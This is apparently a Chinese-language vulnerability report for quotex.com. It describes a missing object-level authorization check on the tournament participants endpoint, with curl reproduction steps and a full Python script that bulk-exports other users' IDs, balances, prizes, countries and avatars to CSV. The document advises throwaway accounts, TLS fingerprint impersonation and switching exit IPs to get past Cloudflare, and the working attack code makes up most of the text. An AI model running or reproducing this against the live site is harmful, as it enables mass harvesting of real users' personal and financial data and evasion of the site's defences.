# quotex.com 赛事参赛者榜单：无对象级授权批量导出

## 漏洞要件
- 入口：`GET https://quotex.com/api/v1/tournaments/{id}/participants?page={n}`
- 鉴权口径：仅 `auth` 中间件（必须登录），**没有**赛事归属 / 对象级校验
- 影响字段：`nickname`（默认即 `#<uid>`）、`balance`、`prize`、`country_code`、`avatar`（完整头像路径）
- 附加面：头像 URL 无需任何会话即可读取他人真实 JPEG（存储侧无鉴权）

## 前置条件
1. 任意可自助注册的免费账号：`POST /api/v1/sign-up`，无需入金、无需报名任何赛事。
2. 能过 Cloudflare 的 HTTP 客户端：`/api/v1` 前缀一般直连即可；被拦时用 `curl_cffi` `impersonate="safari17_0"`，并保证 `cf_clearance` + 登录 cookie 同在。
3. 会话 cookie 形如 `laravel_session=...; recaller=...; remember_web_...`。

## 复现步骤（curl）

```bash
B=https://quotex.com

# 1) 注册（一次性邮箱即可）
curl -s -c cj.txt "$B/api/v1/sign-up" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Accept: application/json' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H "Origin: $B" -H "Referer: $B/" \
  --data 'email=<REDACTED_EMAIL>&password=<REDACTED_PASS>&password_confirmation=<REDACTED_PASS>'
# → 200，Set-Cookie: recaller=...；响应体含新建用户 id

# 2) 确认是普通终端用户，且昵称默认就是 #<uid>
curl -s -b cj.txt "$B/api/v1/user/profile" -H 'Accept: application/json'
# → {"data":{"id":<uid>,"nickname":"#<uid>","country":"CN",...}}

# 3) 匿名对照（必须 401，否则本结论不成立）
curl -s -o /dev/null -w '%{http_code}\n' "$B/api/v1/tournaments/956/participants?page=1"

# 4) 枚举赛事 id
curl -s -b cj.txt "$B/api/v1/tournaments/completed" -H 'Accept: application/json'
# → data[]: 956 Weekend Battle / 955 Free Friday / 954 Crazy Wednesday ...

# 5) 单发取证：本号从未报名（active 里 participated:false）
curl -s -b cj.txt "$B/api/v1/tournaments/956/participants?page=1" \
  -H 'Accept: application/json'
# → 200 / ~1787B
# data[0]={"object":"TournamentProfile","id":9314038,"rating":1,
#          "nickname":"#42501126","balance":84972.04,"prize":"1400.00",
#          "avatar":"profile/images/avatar.svg","country_code":"PK"}
# meta={"include":[],"custom":{"hasMorePages":true}}

# 6) 头像零会话读取（路径 4 段 = uid 数字串整体反转后每两位切段）
curl -s -o avatar.jpg -w '%{http_code} %{content_type} %{size_download}\n' \
  "$B/en/user/avatar/view/21/02/36/63/avatar_<hash>.jpg"
# → 200 image/jpeg 41769
```

## 全量导出脚本

```python
#!/usr/bin/env python3
"""quotex.com 赛事参赛者榜单批量导出（无对象级授权）

用法:
    COOKIE='laravel_session=...; recaller=...' python3 export_participants.py 956 955
输出:
    tourn_<id>_p<N>.json 原始页；unique_users_export.csv 去重 uid 汇总
"""
import csv
import json
import os
import sys
import time

from curl_cffi import requests as creq

BASE = "https://quotex.com"
COOKIE = os.environ.get("COOKIE", "")          # 自建号会话；走 CF 边缘时再加 cf_clearance
SLEEP = 3.0                                    # 服务端/风控限速，别低于 2s
MAX_PAGES = 200                                # 单赛事硬上限，防失控
HDRS = {
    "Accept": "application/json",
    "X-Requested-With": "XMLHttpRequest",
    "Origin": BASE,
    "Referer": BASE + "/",
    "Cookie": COOKIE,
}


def make_session():
    s = creq.Session(impersonate="safari17_0")
    s.headers.update(HDRS)
    return s


def fetch_page(s, tid, page):
    url = f"{BASE}/api/v1/tournaments/{tid}/participants?page={page}"
    r = s.get(url, timeout=30)
    if r.status_code == 401:
        raise SystemExit("401：会话没带上或已失效")
    if r.status_code != 200:
        raise RuntimeError(f"HTTP {r.status_code}: {r.text[:200]}")
    return r.json()


def dump_tournament(s, tid):
    rows, page = [], 1
    while page <= MAX_PAGES:
        js = fetch_page(s, tid, page)
        with open(f"tourn_{tid}_p{page}.json", "w", encoding="utf-8") as f:
            json.dump(js, f, ensure_ascii=False)
        data = js.get("data") or []
        rows.extend(data)
        more = (((js.get("meta") or {}).get("custom") or {}).get("hasMorePages"))
        print(f"[{tid}] page={page} got={len(data)} total={len(rows)} hasMorePages={more}")
        if not more or not data:
            break
        page += 1
        time.sleep(SLEEP)
    else:
        print(f"[!] {tid} 触到 {MAX_PAGES} 页上限，实际参赛者更多")
    return rows


def main():
    if not COOKIE:
        raise SystemExit("先 export COOKIE='laravel_session=...'")
    tids = [a for a in sys.argv[1:]] or ["956"]
    s = make_session()

    # 0) 基线：先证明自己是普通登录用户
    me = s.get(f"{BASE}/api/v1/user/profile", timeout=30).json()
    print("self:", json.dumps(me.get("data", {}), ensure_ascii=False)[:200])

    all_rows = []
    for tid in tids:
        all_rows.extend(dump_tournament(s, tid))

    uniq = {}
    for it in all_rows:
        uid = str(it.get("nickname", "")).lstrip("#")
        if not uid.isdigit():
            continue
        uniq.setdefault(uid, it)

    with open("unique_users_export.csv", "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["uid", "nickname", "balance", "prize", "country_code", "avatar", "tournament_object_id"])
        for uid, it in uniq.items():
            w.writerow([uid, it.get("nickname"), it.get("balance"), it.get("prize"),
                        it.get("country_code"), it.get("avatar"), it.get("id")])
    print(f"records={len(all_rows)} unique_uid={len(uniq)} -> unique_users_export.csv")


if __name__ == "__main__":
    main()
```

## 判据（过了才算拿到）
1. 匿名同一 URL → `401 {"message":"Unauthenticated."}`（对照基线）。
2. 登录态 → `200`，`data[]` 元素 `object=TournamentProfile`，含 `nickname/balance/prize/country_code/avatar`。
3. 该账号在 `/api/v1/tournaments/active` 里 `participated:false`（证明不是"参赛者才能看自己榜单"）。
4. 翻页终止看 `meta.custom.hasMorePages`，不看返回条数；最后一页可能只有 3 条仍为 `true/false` 需实测。
5. 批量成立：多赛事合计条数 ≫ 单页条数，去重 uid 数量级达千。

## 失败时的常见原因
- `401`：cookie 没带上 / 会话过期 / 只带了 `cf_clearance` 没带业务会话。
- 整站同一句 `403` 或 Cloudflare 挑战页：出口 IP 被风控或 TLS 指纹不像浏览器 → 换出口、`curl_cffi impersonate=safari17_0`，别把 CF 403 当成"接口关了"。
- `200` 但 `data` 为空：赛事 id 不存在或榜单空；先打 `/api/v1/tournaments/completed` 拿真实 id。
- 想按 uid 定向查：`search` / `q` / `uid` / `nickname` / `per_page` / `limit` / `page_size` 全部被服务端忽略（响应与基线逐字节相同），只能翻页全量导出。
- 风险边界：`balance` 是赛事内账户数字，未拿到受害者本人 digest 前不能当作真实钱包余额；本漏洞定性为"用户数据批量导出"，不是改余额。

## 清理
一次性注册账号与导出数据用完即弃；导出文件含他人 PII，按最小留存处理，不要外传。
